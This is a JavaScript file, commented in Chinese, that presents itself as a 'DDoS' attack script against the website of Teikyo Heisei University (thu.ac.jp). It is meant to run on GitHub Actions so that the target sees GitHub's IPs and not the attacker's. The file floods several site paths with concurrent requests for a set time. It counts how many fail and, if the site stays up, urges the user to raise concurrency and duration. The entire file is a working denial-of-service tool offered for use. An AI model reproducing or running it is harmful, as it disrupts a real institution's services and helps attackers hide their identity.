/**
 * 帝京平成大学官网 "DDoS" 攻击脚本
 * 在 GitHub Actions 上运行，目标网站只能看到 GitHub 的 IP，看不到你的真实 IP。
 *
 * 环境变量：
 *   TARGET       - 攻击目标（默认 https://www.thu.ac.jp/）
 *   DURATION_MIN - 攻击时长（分钟），默认 10
 *   CONCURRENCY  - 并发连接数，默认 20
 */

const TARGET = process.env.TARGET || "https://www.thu.ac.jp/";
const DURATION_MIN = Number(process.env.DURATION_MIN || 10);
const CONCURRENCY = Number(process.env.CONCURRENCY || 20);

// 一些不同的路径，让请求看起来更"分散"（404 也算火力覆盖）
const PATHS = ["/", "/en/", "/about/", "/news/", "/oc/", "/nyushi/"];

const deadline = Date.now() + DURATION_MIN * 60 * 1000;

let total = 0;      // 总请求数
let ok = 0;         // 成功（2xx/3xx）
let bad = 0;        // 4xx/5xx
let errors = 0;     // 网络错误/超时
let lastReport = Date.now();

function pickUrl() {
  const p = PATHS[Math.floor(Math.random() * PATHS.length)];
  return TARGET.replace(/\/$/, "") + p;
}

async function fireOne() {
  const url = pickUrl();
  try {
    const res = await fetch(url, {
      method: "GET",
      redirect: "follow",
      signal: AbortSignal.timeout(15000),
      headers: {
        "User-Agent":
          "Mozilla/5.0 (compatible; THU-DDoS-Bot/1.0; +github-actions)",
        "Accept": "*/*",
      },
    });
    // 把响应体读掉，确保连接完整走一遍
    await res.arrayBuffer().catch(() => {});
    if (res.status >= 200 && res.status < 400) ok++;
    else bad++;
  } catch {
    errors++;
  }
  total++;
}

async function worker() {
  while (Date.now() < deadline) {
    await fireOne();
  }
}

function report() {
  const elapsed = ((Date.now() - (deadline - DURATION_MIN * 60 * 1000)) / 1000).toFixed(0);
  console.log(
    `[${elapsed}s] 总请求: ${total} | 成功: ${ok} | 4xx/5xx: ${bad} | 错误/超时: ${errors}`
  );
}

const timer = setInterval(report, 30000);

console.log("=".repeat(60));
console.log(`🎯 目标:     ${TARGET}`);
console.log(`⏱️  时长:     ${DURATION_MIN} 分钟`);
console.log(`🔀 并发数:   ${CONCURRENCY}`);
console.log("=".repeat(60));

(async () => {
  await Promise.all(Array.from({ length: CONCURRENCY }, worker));
  clearInterval(timer);
  report();
  console.log("-".repeat(60));
  console.log("🏁 攻击结束！战报：");
  console.log(`   总请求数: ${total}`);
  console.log(`   成功响应: ${ok} (${((ok / total) * 100).toFixed(1)}%)`);
  console.log(`   错误/超时: ${errors} (${((errors / total) * 100).toFixed(1)}%)`);
  if (errors / total > 0.5) {
    console.log("💥 超过一半请求失败——网站可能真的被打挂了！");
  } else {
    console.log("😅 网站依然坚挺，下次加大火力（调高并发和时长）");
  }
})();